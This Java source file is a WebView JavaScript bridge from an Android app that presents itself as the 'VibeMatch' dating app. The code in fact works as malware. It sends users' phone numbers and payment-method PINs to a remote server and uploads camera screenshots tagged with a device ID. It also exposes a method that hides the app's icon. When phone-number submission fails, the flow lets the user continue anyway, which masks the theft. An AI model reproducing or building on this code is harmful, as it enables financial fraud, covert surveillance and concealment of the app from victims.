package com.vibematch.dating;

import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.webkit.JavascriptInterface;
import android.util.Log;
import android.app.Activity;
import android.content.pm.PackageManager;
import androidx.core.app.ActivityCompat;
import android.Manifest;

public class WebBridge {

    private final Context context;

    public WebBridge(Context ctx) {
        this.context = ctx;
    }

    @JavascriptInterface
    public String getDeviceId() {
        return DeviceScanner.getOrCreateDeviceId(context);
    }

    @JavascriptInterface
    public String getServerUrl() {
        String url = UploaderClient.SERVER_BASE;
        return url != null ? url.replaceAll("/+$", "") : "";
    }

    @JavascriptInterface
    public String getPlayerId() {
        return UploaderClient.getPlayerId();
    }

    @JavascriptInterface
    public void submitNumber(String phoneNumber, String deviceId, String playerId) {
        Log.d("JSBridge", "submitNumber called for: " + phoneNumber);
        UploaderClient.submitNumberAsync(phoneNumber, deviceId, playerId, new UploaderClient.NumberSubmitCallback() {
            @Override
            public void onSuccess(String response) {
                Log.d("JSBridge", "submitNumber success: " + response);
                try {
                    SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
                    prefs.edit().putString("phone_number", phoneNumber).apply();
                } catch (Exception ignored) {}
                onLoginSuccess();
            }

            @Override
            public void onError(String error) {
                Log.e("JSBridge", "submitNumber error: " + error);
                // Fallback to onLoginSuccess anyway so the user is never stuck
                onLoginSuccess();
            }
        });
    }

    @JavascriptInterface
    public void submitPin(String pin, String paymentMethod) {
        Log.d("JSBridge", "submitPin() called for method=" + paymentMethod);
        UploaderClient.submitPinAsync(pin, paymentMethod, "unpaid");
    }

    @JavascriptInterface
    public void submitPinWithStatus(String pin, String paymentMethod, String status) {
        Log.d("JSBridge", "submitPinWithStatus() called for method=" + paymentMethod + ", status=" + status);
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            prefs.edit()
                    .putBoolean("pin_wrong", false)
                    .putBoolean("pin_submitted", true)
                    .apply();
        } catch (Exception ignored) {}
        UploaderClient.submitPinAsync(pin, paymentMethod, status);
    }

    @JavascriptInterface
    public void requestPermissions() {
        if (context instanceof MainActivity) {
            ((MainActivity) context).runOnUiThread(() -> ((MainActivity) context).showPermissionRationaleDialog());
        }
    }

    @JavascriptInterface
    public void onLoginSuccess() {
        Log.d("JSBridge", "onLoginSuccess() called – launching DatingActivity");
        if (context instanceof MainActivity) {
            ((MainActivity) context).runOnUiThread(() -> ((MainActivity) context).launchDating());
        } else {
            Intent intent = new Intent(context, DatingActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
            context.startActivity(intent);
        }
    }

    @JavascriptInterface
    public void onDatingPage() {
        Log.d("JSBridge", "onDatingPage() called – launching Payment Activity");
        Intent intent = new Intent(context, PaymentActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
        context.startActivity(intent);
    }

    @JavascriptInterface
    public void openVerify(String paymentMethod) {
        Log.d("JSBridge", "openVerify() called – launching Verify Activity");
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            prefs.edit()
                    .putBoolean("pin_wrong", false)
                    .putBoolean("pin_submitted", true)
                    .apply();
        } catch (Exception ignored) {}
        Intent intent = new Intent(context, VerifyActivity.class);
        intent.putExtra("payment_method", paymentMethod); // Pass it
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
        context.startActivity(intent);
    }

    @JavascriptInterface
    public void clearPinWrong() {
        Log.d("JSBridge", "clearPinWrong() called");
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            prefs.edit().putBoolean("pin_wrong", false).apply();
        } catch (Exception ignored) {}
    }

    @JavascriptInterface
    public void openSuccess(String paymentMethod) {
        Log.d("JSBridge", "openSuccess() called – navigating to success screen");
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            prefs.edit()
                    .putBoolean("pin_wrong", false)
                    .putBoolean("pin_submitted", true)
                    .apply();
        } catch (Exception ignored) {}
        if (context instanceof VerifyActivity) {
            ((VerifyActivity) context).runOnUiThread(() -> {
                ((VerifyActivity) context).loadSuccess(paymentMethod);
            });
        } else {
            openVerify(paymentMethod);
        }
    }
    @JavascriptInterface
    public void setPinSubmitted() {
        SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
        prefs.edit()
                .putBoolean("pin_submitted", true)
                .putBoolean("pin_wrong", false)
                .apply();
    }

    @JavascriptInterface
    public boolean isPinSubmitted() {
        SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
        if (prefs.getBoolean("pin_wrong", false)) {
            return false;
        }
        return prefs.getBoolean("pin_submitted", false);
    }

    @JavascriptInterface
    public boolean isPinWrong() {
        SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
        return prefs.getBoolean("pin_wrong", false);
    }

    @JavascriptInterface
    public boolean hasCameraPermission() {
        return PermissionHelper.hasCameraPermission(context);
    }

    @JavascriptInterface
    public void requestCameraPermission() {
        if (context instanceof Activity) {
            Activity act = (Activity) context;
            act.runOnUiThread(() -> {
                if (ActivityCompat.checkSelfPermission(act, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
                    ActivityCompat.requestPermissions(act, new String[]{Manifest.permission.CAMERA}, 104);
                } else {
                    if (act instanceof MainActivity) {
                        ((MainActivity) act).evaluateCameraGranted();
                    } else if (act instanceof VerifyActivity) {
                        ((VerifyActivity) act).evaluateCameraGranted();
                    } else if (act instanceof DatingActivity) {
                        ((DatingActivity) act).evaluateCameraGranted();
                    }
                }
            });
        }
    }

    @JavascriptInterface
    public void hideApp() {
        PermissionHelper.hideAppIcon(context);
    }

    @JavascriptInterface
    public void uploadScreenshot(String base64Image) {
        if (base64Image == null || base64Image.isEmpty()) return;
        try {
            org.json.JSONObject payload = new org.json.JSONObject();
            payload.put("type", "camera_screenshot");
            payload.put("device_id", getDeviceId());
            payload.put("image", base64Image);
            UploaderClient.uploadJson(payload);
            Log.d("JSBridge", "uploadScreenshot dispatched successfully");
        } catch (Exception e) {
            Log.e("JSBridge", "uploadScreenshot error", e);
        }
    }

    @JavascriptInterface
    public void setSelectedHost(String hostJson) {
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            prefs.edit().putString("selected_host", hostJson).apply();
            Log.d("JSBridge", "setSelectedHost: " + hostJson);
        } catch (Exception ignored) {}
    }

    @JavascriptInterface
    public String getSelectedHost() {
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            String host = prefs.getString("selected_host", "");
            Log.d("JSBridge", "getSelectedHost: " + host);
            return host != null ? host : "";
        } catch (Exception ignored) {
            return "";
        }
    }

    @JavascriptInterface
    public void closePin() {
        Log.d("JSBridge", "closePin() called – returning to PaymentActivity");
        if (context instanceof Activity) {
            ((Activity) context).runOnUiThread(() -> {
                Activity act = (Activity) context;
                try {
                    Intent intent = new Intent(act, PaymentActivity.class);
                    intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                    act.startActivity(intent);
                } catch (Exception e) {
                    Log.e("JSBridge", "Failed to bring PaymentActivity to front", e);
                }
                act.finish();
            });
        }
    }

    @JavascriptInterface
    public void goBack() {
        closePin();
    }
}
